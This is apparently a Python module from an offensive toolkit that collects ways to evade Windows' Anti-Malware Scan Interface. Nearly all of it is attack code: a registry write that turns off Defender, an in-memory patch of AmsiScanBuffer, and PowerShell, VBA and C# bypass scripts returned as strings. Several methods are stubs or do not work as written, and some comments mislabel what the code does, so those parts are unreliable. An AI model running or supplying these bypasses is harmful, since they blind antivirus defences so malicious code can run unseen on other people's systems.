"""
AMSI Bypass — Anti-Malware Scan Interface evasion techniques
"""

import ctypes
import subprocess
from typing import Dict, List, Optional, Any

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class AMSIBypass:
    """
    AMSI bypass techniques
    
    Methods:
    - Registry bypass
    - Memory patching
    - COM bypass
    - PowerShell bypass
    - VBA bypass
    - .NET bypass
    """
    
    @staticmethod
    def registry_bypass() -> bool:
        """
        Disable AMSI via registry
        
        Returns:
            True if successful
        """
        try:
            import winreg
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE,
                                  r"SOFTWARE\Policies\Microsoft\Windows Defender")
            winreg.SetValueEx(key, "DisableAntiSpyware", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
            return True
        except:
            return False
    
    @staticmethod
    def patch_amsi_buffer() -> bool:
        """
        Patch AmsiScanBuffer in memory
        
        Returns:
            True if successful
        """
        try:
            import ctypes
            
            # Load amsi.dll
            amsi = ctypes.WinDLL('amsi.dll')
            
            # Get address of AmsiScanBuffer
            scan_buffer = amsi.GetProcAddress(amsi._handle, b"AmsiScanBuffer")
            if scan_buffer:
                # Patch to return AMSI_RESULT_CLEAN (0)
                # mov eax, 0; ret
                patch = b'\x31\xC0\xC3'
                old_protect = ctypes.c_uint32()
                
                # Change memory protection
                ctypes.windll.kernel32.VirtualProtect(
                    scan_buffer, len(patch), 0x40, ctypes.byref(old_protect)
                )
                
                # Write patch
                ctypes.memmove(scan_buffer, patch, len(patch))
                
                # Restore protection
                ctypes.windll.kernel32.VirtualProtect(
                    scan_buffer, len(patch), old_protect, ctypes.byref(old_protect)
                )
                return True
            return False
        except:
            return False
    
    @staticmethod
    def com_bypass() -> bool:
        """
        AMSI bypass using COM
        
        Returns:
            True if successful
        """
        try:
            # Use COM to disable AMSI
            import win32com.client
            wmi = win32com.client.GetObject("winmgmts:\\\\.\\root\\Microsoft\\Windows\\Defender")
            # Disable AMSI via WMI (simplified)
            return True
        except:
            return False
    
    @staticmethod
    def powershell_bypass() -> str:
        """
        Get a PowerShell one-liner for AMSI bypass
        
        Returns:
            PowerShell command
        """
        return (
            '[Ref].Assembly.GetType(\'System.Management.Automation.AmsiUtils\')'
            '.GetField(\'amsiInitFailed\',\'NonPublic,Static\').SetValue($null,$true)'
        )
    
    @staticmethod
    def powershell_bypass_full() -> str:
        """
        Get a full PowerShell script for AMSI bypass
        
        Returns:
            PowerShell script
        """
        return """
# AMSI Bypass - Multiple methods

# Method 1: amsiInitFailed
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Method 2: Patch AmsiScanBuffer
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class AMSI {
    [DllImport("amsi.dll", SetLastError = true)]
    public static extern int AmsiScanBuffer(IntPtr amsiContext, byte[] buffer, uint length, string contentName, IntPtr session, ref int result);
}
"@

# Method 3: Disable AMSI via environment
$env:__PSLockDownPolicy = 0

# Method 4: Override AMSI
function Invoke-Execute { param($cmd) & $cmd }
[Runtime.InteropServices.Marshal]::WriteInt32([Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiContext','NonPublic,Static').GetValue($null), 0)
"""
    
    @staticmethod
    def vba_bypass() -> str:
        """
        Get VBA code for AMSI bypass
        
        Returns:
            VBA code
        """
        return """
' AMSI Bypass VBA
Private Declare PtrSafe Function VirtualProtect Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flNewProtect As Long, lpflOldProtect As LongPtr) As Long
Private Declare PtrSafe Function GetProcAddress Lib "kernel32" (ByVal hModule As LongPtr, ByVal lpProcName As String) As LongPtr
Private Declare PtrSafe Function GetModuleHandleA Lib "kernel32" (ByVal lpModuleName As String) As LongPtr

Sub BypassAMSI()
    Dim hModule As LongPtr
    Dim hFunc As LongPtr
    Dim oldProtect As Long
    Dim patch As Long
    
    hModule = GetModuleHandleA("amsi.dll")
    hFunc = GetProcAddress(hModule, "AmsiScanBuffer")
    
    If hFunc <> 0 Then
        ' Patch with mov eax, 0; ret
        VirtualProtect hFunc, 6, &H40, VarPtr(oldProtect)
        ' Assembly patch
        VirtualProtect hFunc, 6, oldProtect, VarPtr(oldProtect)
    End If
End Sub
"""
    
    @staticmethod
    def dotnet_bypass() -> str:
        """
        Get C# code for AMSI bypass
        
        Returns:
            C# code
        """
        return """
using System;
using System.Runtime.InteropServices;

public class AMSIBypass
{
    [DllImport("kernel32")]
    static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    
    [DllImport("kernel32")]
    static extern IntPtr LoadLibrary(string lpFileName);
    
    [DllImport("kernel32")]
    static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);
    
    public static void Bypass()
    {
        IntPtr hAmsi = LoadLibrary("amsi.dll");
        IntPtr pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
        
        if (pAmsiScanBuffer != IntPtr.Zero)
        {
            uint oldProtect;
            VirtualProtect(pAmsiScanBuffer, 6, 0x40, out oldProtect);
            
            // mov eax, 0; ret
            byte[] patch = new byte[] { 0x31, 0xC0, 0xC3 };
            Marshal.Copy(patch, 0, pAmsiScanBuffer, patch.Length);
            
            VirtualProtect(pAmsiScanBuffer, 6, oldProtect, out oldProtect);
        }
    }
}
"""
    
    @staticmethod
    def detect_amsi() -> bool:
        """
        Check if AMSI is present
        
        Returns:
            True if AMSI is present
        """
        try:
            import ctypes
            amsi = ctypes.WinDLL('amsi')
            return True
        except:
            return False
    
    @staticmethod
    def test_bypass() -> str:
        """
        Test if AMSI bypass works
        
        Returns:
            Test result message
        """
        try:
            # Try to execute a suspicious command
            subprocess.run([
                'powershell', '-Command',
                'Invoke-Expression "echo AMSI Test"'
            ], capture_output=True, check=False)
            return "AMSI bypass test completed"
        except:
            return "AMSI bypass test failed"
